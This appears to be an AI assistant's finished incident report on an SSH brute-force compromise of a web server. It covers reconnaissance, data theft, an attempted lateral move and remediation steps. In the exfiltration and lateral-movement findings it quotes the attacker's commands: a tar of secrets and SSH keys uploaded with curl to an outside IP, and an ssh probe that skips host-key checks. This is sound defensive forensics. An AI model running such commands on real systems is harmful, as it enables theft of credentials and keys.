Report finalized and accepted. Here's the complete findings:

---

# Incident Report — web01 (Ubuntu 22.04 LTS)

## Summary

The `deploy` service account on web01 was compromised via SSH brute-force on **April 13, 2026 at 02:13 UTC**. The attacker exfiltrated application secrets, configuration files, and SSH private keys, then attempted lateral movement to an internal host. No privilege escalation or persistence was established.

---

## Findings

### 1. SSH Brute-Force Attack — CONFIRMED (high confidence)

**Attacker IP:** `198.51.100.147`
**Target:** `deploy` account
**When:** Apr 13, 02:11:00 – 02:13:15 (auth.log lines 225–270)

46 failed password attempts in ~2 minutes, evenly spaced at ~3-second intervals from rotating source ports. This is consistent with automated password-cracking tooling (e.g., Hydra, Medusa). The IP is not in known threat-intel feeds.

**Why confident:** Independently verified against raw auth.log — 46 failed-password entries from a single IP targeting a single user.

### 2. Successful Login After Brute-Force — CONFIRMED (high confidence)

**When:** Apr 13, 02:13:22 (auth.log line 271)
**Method:** Password authentication
**Session duration:** ~24 minutes (closed at 02:37:42, line 275)

The password was cracked 7 seconds after the last failed attempt. No account lockout or rate-limiting was in effect.

**Why confident:** Independently verified — both failed attempts and successful login from the same IP confirmed in the log.

### 3. Data Exfiltration — CONFIRMED (high confidence)

The attacker executed these commands during their session (bash_history lines 19–21):

```
tar czf /tmp/.c.tgz /var/www/shop/.env /var/www/shop/config /home/deploy/.ssh
curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u
rm -f /tmp/.c.tgz
```

**What was stolen:**
- `/var/www/shop/.env` — application secrets (database credentials, API keys, encryption keys)
- `/var/www/shop/config/` — full Laravel configuration directory
- `/home/deploy/.ssh/` — SSH private keys (id_ed25519), known_hosts, and potentially authorized_keys

The exfiltration destination (`198.51.100.147:8000`) matches the brute-force source IP, confirming same-actor attribution. The archive was deleted afterward to cover tracks.

**Why confident:** Commands are plainly recorded in deploy's bash_history with no ambiguity.

### 4. Host Reconnaissance — CONFIRMED (high confidence)

Before exfiltration, the attacker ran (bash_history lines 14–18):
- `id` / `uname -a` — system identification
- `cat /etc/passwd` — user enumeration
- `ls -la /var/www/shop` — web application discovery
- `cat /var/www/shop/.env` — secret harvesting

This is a textbook post-compromise recon sequence.

### 5. Lateral Movement Attempt — INFERENCE (medium confidence)

The attacker ran (bash_history line 23):
```
ssh -o StrictHostKeyChecking=no -i ~/.ssh/id_ed25519 deploy@10.20.0.31 'hostname; id'
```

This used the deploy account's private key to probe internal host `10.20.0.31`. The `-o StrictHostKeyChecking=no` bypasses host-key verification. **Whether the connection succeeded cannot be determined from web01's evidence alone** — the target host's logs would need to be examined.

**Why inference:** The command is in the history, but we lack the target host's logs to confirm success or failure.

### 6. No Privilege Escalation or Persistence — CONFIRMED (high confidence)

- No sudo commands by `deploy` in auth.log
- No new user accounts created
- No persistence mechanisms found (no rogue cron jobs, systemd units, SSH authorized_keys modifications, shell profile backdoors, or ld.so.preload entries)
- No webshells found
- Alice's history shows only routine admin activity

**Why confident:** Auth log, persistence scan, and webshell scan all clean.

### 7. Background SSH Scanning — INFERENCE (low confidence)

15 other external IPs each made exactly 1 failed SSH login targeting common usernames (admin, oracle, test, user, ubuntu). This is normal internet background noise. None succeeded.

---

## Attack Timeline

| Time (Apr 13) | Event | Source |
|---|---|---|
| 02:11:00 | Brute-force begins (46 attempts) | auth.log:225 |
| 02:13:15 | Last failed attempt | auth.log:270 |
| 02:13:22 | Successful password login as `deploy` | auth.log:271 |
| ~02:14–02:20 | Recon: `id`, `uname -a`, `cat /etc/passwd`, app discovery | bash_history:14-18 |
| ~02:20–02:30 | Archive + exfil sensitive files to 198.51.100.147:8000 | bash_history:19-21 |
| ~02:30–02:37 | Lateral movement attempt to 10.20.0.31 | bash_history:23 |
| 02:37:42 | Session closed | auth.log:275 |

---

## Immediate Recommendations

1. **Rotate all secrets** in `/var/www/shop/.env` — database passwords, API keys, encryption keys are compromised
2. **Revoke deploy's SSH keys** — the private key (id_ed25519) was exfiltrated and can be used to access any host that trusts it
3. **Investigate 10.20.0.31** — check its auth.log for a successful login from web01's IP around 02:30 Apr 13
4. **Enforce key-only SSH** — disable `PasswordAuthentication` in sshd_config
5. **Implement fail2ban or rate-limiting** — 46 attempts in 2 minutes should have triggered a lockout
6. **Block 198.51.100.147** at the perimeter firewall